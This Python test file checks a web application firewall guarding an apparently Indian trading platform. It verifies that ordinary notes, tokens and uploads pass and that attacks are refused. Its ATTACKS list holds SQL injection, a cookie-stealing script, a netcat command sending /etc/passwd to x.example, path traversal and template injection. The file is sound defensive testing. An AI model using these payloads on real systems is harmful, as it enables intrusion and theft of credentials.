"""AT-09: the web application firewall in front of the website and the API.

The edge proxy runs with the configuration and the rules it has on the server. Behind it is a
program that says yes to everything, so an answer other than 200 is the firewall's.
"""

from __future__ import annotations

import json
import re
import secrets
import threading
import time
from collections.abc import Iterator
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

import httpx
import pytest
from aadhi_contracts import operations
from aadhi_control import security
from aadhi_evidence import tracker
from aadhi_sdk import signals
from aadhi_sdk.ids import new_id
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

pytestmark = [
    pytest.mark.req("V3-05.02"), pytest.mark.at("AT-09"), pytest.mark.scenario("AT-09.15"),
]  # fmt: skip

ATTACKS = {
    "SQL": "1' OR '1'='1' UNION SELECT password_hash FROM users-- -",
    "script": "<script>document.location='//x.example/?c='+document.cookie</script>",
    "command": "; cat /etc/passwd | nc x.example 4444",
    "file": "../../../../etc/passwd",
    "program": "{{ self.__init__.__globals__.os.popen('id').read() }}",
}
# What people write in notes, names and reasons, with words and signs that attacks use too.
ORDINARY = [
    "Bought on the breakout, sold half at 5% & moved the stop to cost.",
    "Don't chase: price > 2,450 and RSI < 30 -> wait for the next day's open.",
    "Select the top 5 from the Nifty 50 where the drawdown is lowest; update weekly.",
    "system(1) = trend, system(2) = reversal; eval both after 30 days",
    "Exit or hold? 1 = exit, 2 = hold (my own rule, it's from 2019).",
    "Union Bank & HDFC Bank: drop the first, insert the second into the basket.",
    "Order by value; if qty=10 or qty=20 then use a limit order -- see the note.",
    "शेयर बाज़ार में धैर्य रखें। लाभ की कोई गारंटी नहीं है।",
    "Profit/loss: ₹1,234.50 (net), charges = ₹20 + GST @ 18%",
    "https://www.nseindia.com/get-quotes/equity?symbol=RELIANCE&series=EQ",
    "if close > sma(close, 20) and volume > 1.5 * sma(volume, 20):\n    buy(percent=10)\nelse:\n    exit()",
]


class _Yes(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _answer(self) -> None:
        self.server.seen.append(self.path)  # type: ignore[attr-defined]
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    do_GET = do_POST = do_PUT = do_PATCH = do_DELETE = _answer

    def log_message(self, *args: object) -> None:
        pass


@pytest.fixture(scope="module")
def guarded(edge: Any, tmp_path_factory: pytest.TempPathFactory) -> Iterator[Any]:
    if edge is None:
        pytest.skip("the edge proxy is not installed")
    server = ThreadingHTTPServer(("127.0.0.1", 0), _Yes)
    server.seen = []  # type: ignore[attr-defined]
    threading.Thread(target=server.serve_forever, daemon=True).start()
    here = f"127.0.0.1:{server.server_address[1]}"
    names = {operation.owner for operation in operations.OPERATIONS} | {"web"}
    with edge(tmp_path_factory.mktemp("edge"), dict.fromkeys(names, here)) as running:
        yield running, server.seen  # type: ignore[attr-defined]
    server.shutdown()


@pytest.fixture
def client() -> Iterator[httpx.Client]:
    with httpx.Client(timeout=20) as opened:
        yield opened


def addresses(edge: Any) -> list[str]:
    """The API's own address, and the website's, which passes the browser's calls on."""
    return [f"http://127.0.0.1:{edge.api}", f"http://127.0.0.1:{edge.web}/api"]


async def test_nothing_the_platform_is_used_with_is_refused(
    platform: Any, guarded: Any, client: httpx.Client
) -> None:
    from .._platform import Workspace

    edge, _ = guarded
    before: list[Any] = []
    platform.record = before  # signing up and signing in, which come before the rest
    workspace = await Workspace.create(platform)
    await workspace.exercise()
    sent = [one for one in [*before, *workspace.sent] if not one.operation.internal]
    names = {one.operation.operation_id for one in sent}
    assert {"signIn", "verifyMfa", "submitOrder", "createImport", "createStrategyVersion"} <= names
    refused = {}
    for one in sent:
        if one.operation.phase != "beta":
            continue
        for address in addresses(edge):
            answer = client.request(
                one.operation.method, address + one.path, params=one.params, json=one.json,
                data=one.data, files={"file": ("tradebook.csv", one.file)} if one.file else None,
                headers={**workspace.manager.headers, **(one.headers or {})},
            )  # fmt: skip
            if answer.status_code != 200:
                refused[one.operation.operation_id] = (answer.status_code, one.path, one.json)
    assert not refused


def test_ordinary_sentences_and_any_password_pass(guarded: Any, client: httpx.Client) -> None:
    edge, _ = guarded
    refused = []
    for address in addresses(edge):
        for text in ORDINARY:
            body = {"name": text, "description": text, "spec": {"notes": [{"text": text}]}}
            if client.post(f"{address}/v1/strategies", json=body).status_code != 200:
                refused.append(text)
    for address in (f"http://127.0.0.1:{edge.api}/v1/auth", f"http://127.0.0.1:{edge.web}/session"):
        for text in ATTACKS.values():
            body = {"email": "a@example.com", "password": text}
            if client.post(f"{address}/sign-in", json=body).status_code != 200:
                refused.append(text)
    assert not refused


def test_signed_signals_pass_whatever_their_random_parts_are(
    guarded: Any, client: httpx.Client
) -> None:
    """A signature is 64 random bytes and must never look like an attack by chance."""
    key, address = Ed25519PrivateKey.generate(), f"http://127.0.0.1:{guarded[0].api}"
    for n in range(60):
        message = {
            "provider_id": new_id("signal_source"), "key_id": new_id("signal_key"),
            "external_id": f"vendor/{n}", "nonce": secrets.token_hex(16),
            "sent_at": "2026-12-28T09:30:00Z", "expires_at": "2026-12-28T09:40:00Z",
            "strategy_ref": "trend@1", "account_scope_ref": new_id("account"),
            "instrument_id": new_id("instrument"), "side": "BUY", "parameters": {"quantity": "2"},
        }  # fmt: skip
        answer = client.post(f"{address}/v1/signals", json=signals.sign(message, key))
        assert answer.status_code == 200, message


def test_a_token_passes_whatever_its_random_part_is(guarded: Any, client: httpx.Client) -> None:
    """An invitation, a session or a live connection must not fail because its random letters
    spell the end of a file name. A real attack in the same field is still refused."""
    edge, _ = guarded
    api, web = f"http://127.0.0.1:{edge.api}", f"http://127.0.0.1:{edge.web}"
    fields = {
        "invitations/accept": "invitation_token", "refresh": "refresh_token",
        "mfa/verify": "mfa_token",
    }  # fmt: skip

    def ask(token: str) -> list[int]:
        asked = [
            client.post(f"{address}/v1/auth/{path}", json={field: token})
            for address in addresses(edge) for path, field in fields.items()
        ]  # fmt: skip
        asked += [
            client.post(f"{api}/v1/auth/organization/finish", json={"sign_in_token": token}),
            client.get(f"{web}/accept-invitation", params={"token": token}),
            client.get(f"{api}/v1/stream", params={"ticket": token}),
            client.get(f"{web}/v1/stream", params={"ticket": token}),
        ]
        return [answer.status_code for answer in asked]

    for start in ("nsr", "NSR", "cvs", "CvS", "env", "git", "bak", "ini", "ssh", "sql"):
        token, _ = security.new_opaque_token("inv", new_id("tenant"), new_id("invitation"))
        kept, secret = token.rsplit(".", 1)
        assert {*ask(f"{kept}.{start}{secret[3:]}")} == {200}, start
    for kind in ("SQL", "script"):
        assert {*ask(ATTACKS[kind])} == {403}, kind


@pytest.mark.parametrize("kind", ATTACKS)
def test_an_attack_is_refused_and_not_written_down(
    guarded: Any, client: httpx.Client, kind: str
) -> None:
    edge, seen = guarded
    mark = secrets.token_hex(8)  # finds this request again in the log
    attack = ATTACKS[kind] + " " + mark
    before = len(seen)
    for address in addresses(edge):
        for answer in (
            client.get(f"{address}/v1/markets/instruments", params={"query": attack}),
            client.post(f"{address}/v1/strategies", json={"kind": attack}),
            client.post(f"{address}/v1/strategies", json={"spec": {"steps": [{"code": attack}]}}),
        ):
            assert answer.status_code == 403, answer.request.url
            assert answer.headers["content-type"].startswith("application/problem+json")
            assert answer.json()["code"] == "FORBIDDEN" and mark not in answer.text
    assert len(seen) == before, "a service saw an attack"
    firewall = [
        entry
        for line in edge.log.read_text().splitlines()
        if (entry := json.loads(line)).get("logger") == "http.handlers.waf" and "uri" in entry
    ]
    assert {entry["rule_id"] for entry in firewall[-6:]} <= {*range(1000920, 1000945), 949110}
    assert not any(mark in json.dumps(entry) for entry in firewall)


@pytest.mark.parametrize("kind", ["script", "file"])
def test_in_a_text_people_write_other_attacks_are_still_refused(
    guarded: Any, client: httpx.Client, kind: str
) -> None:
    edge, _ = guarded
    for address in addresses(edge):
        answer = client.post(f"{address}/v1/strategies", json={"description": ATTACKS[kind]})
        assert answer.status_code == 403


def test_no_request_keeps_the_firewall_busy(guarded: Any, client: httpx.Client) -> None:
    """What the rules read is limited, so the slowest request that is let in ends soon, and a
    larger one is refused before it is read. Anybody can send these: no account is needed."""
    edge, _ = guarded
    words, signs = ["select a, b ( or x " * 3] * 480, "' or a= " * 3800
    for address in addresses(edge):
        for body in ({"spec": words}, {"kind": signs}):
            began = time.monotonic()
            client.post(f"{address}/v1/strategies", json=body)
            assert time.monotonic() - began < 5  # 0.4 s on an idle machine, minutes before
        for body in ({"spec": "a" * 40_000}, {"spec": ["a"] * 1_000}):
            answer = client.post(f"{address}/v1/strategies", json=body)
            assert answer.status_code in {400, 413}, answer.status_code
        query = {"query": "a" * 5_000}
        assert client.get(f"{address}/v1/markets/instruments", params=query).status_code == 400
    for address in (f"http://127.0.0.1:{edge.api}/v1/auth", f"http://127.0.0.1:{edge.web}/session"):
        answer = client.post(f"{address}/sign-in", json={"password": "a" * 9_000})
        assert answer.status_code == 413


def largest(schema: dict[str, Any], schemas: dict[str, Any], inside: tuple[str, ...] = ()) -> tuple[int, int]:  # fmt: skip
    """The most values and, about, the most bytes a body of this schema can have. A letter
    counts three bytes where any text is allowed, as in Hindi."""
    if ref := schema.get("$ref"):
        name = ref.rsplit("/", 1)[1]
        return (1, 40) if name in inside else largest(schemas[name], schemas, (*inside, name))
    if choices := schema.get("oneOf") or schema.get("anyOf"):
        found = [largest(choice, schemas, inside) for choice in choices]
        return max(v for v, _ in found), max(b for _, b in found)
    if parts := schema.get("allOf"):
        found = [largest(part, schemas, inside) for part in parts]
        return sum(v for v, _ in found), sum(b for _, b in found)
    if fields := schema.get("properties"):
        found = [largest(field, schemas, inside) for field in fields.values()]
        names = sum(len(name) + 4 for name in fields)
        return sum(v for v, _ in found), sum(b for _, b in found) + names
    if items := schema.get("items"):
        values, size = largest(items, schemas, inside)
        most = schema.get("maxItems", 20)
        return values * most, size * most
    plain = schema.get("pattern") or schema.get("enum") or schema.get("format")
    return 1, schema.get("maxLength", 40) * (1 if plain else 3)


def test_every_operation_fits_what_the_firewall_reads() -> None:
    """Whatever the contract allows a client to send gets through: it fits the limits, or its path
    is one the rules do not read."""
    contract = json.loads((tracker.REPO / "packages/contracts/dist/openapi.json").read_text())
    rules = (tracker.REPO / "platform/edge/waf.caddy").read_text()
    [unread] = re.findall(r'"@rx (\S+)" "id:1000032,', rules)
    [small] = re.findall(r'"@rx (\S+)" "id:1000031,', rules)
    too_large = {}
    for operation in operations.OPERATIONS:
        if operation.internal or operation.phase != "beta":
            continue
        path = re.sub(r"\{\w+\}", "x1", operation.path)
        body = contract["paths"][operation.path][operation.method.lower()].get("requestBody", {})
        for media in body.get("content", {}).values():
            values, size = largest(media["schema"], contract["components"]["schemas"])
            limit = 8_192 if re.search(small, path) else 32_768
            if (values > 500 or size > limit) and not re.search(unread, path):
                too_large[operation.operation_id] = (values, size)
    assert not too_large


def test_large_documents_pass_whatever_they_are_called(guarded: Any, client: httpx.Client) -> None:
    """A trade file of nearly 10 MB and a statement of 5,000 trades reach their service."""
    edge, _ = guarded
    trade = {
        "venue_execution_id": "E1", "venue_order_id": "O1", "instrument_id": "ins_x",
        "side": "BUY", "quantity": "10", "price": "2331.50",
        "executed_at": "2026-11-03T09:20:15Z", "fees": "1.2",
    }  # fmt: skip
    file = b"symbol,select,union\n" * 480_000
    for address in addresses(edge):
        for name in ("Trade's report.csv", "final; v2.csv", "a=b.csv"):
            for path in ("imports", "imports/columns"):
                answer = client.post(
                    f"{address}/v1/{path}", data={"source": "GENERIC_CSV"},
                    files={"file": (name, file)},
                )  # fmt: skip
                assert answer.status_code == 200, (path, name)
        for path in ("accounts/acc_x/statement-reconciliations", "passport/verify"):
            answer = client.post(f"{address}/v1/{path}", json={"trades": [trade] * 5_000})
            assert answer.status_code == 200, path


def test_a_body_that_is_not_what_it_says_is_refused(guarded: Any, client: httpx.Client) -> None:
    edge, seen = guarded
    before = len(seen)
    for address in addresses(edge):
        for body in (b'{"name": ', b'{"a":' * 200 + b"1" + b"}" * 200):
            answer = client.post(
                f"{address}/v1/strategies", content=body,
                headers={"Content-Type": "application/json"},
            )  # fmt: skip
            assert answer.status_code == 400 and answer.json()["code"] == "VALIDATION_FAILED"
    assert len(seen) == before
    assert not re.search(r"Coraza: ", edge.log.read_text()), "a rule logs what it matched"
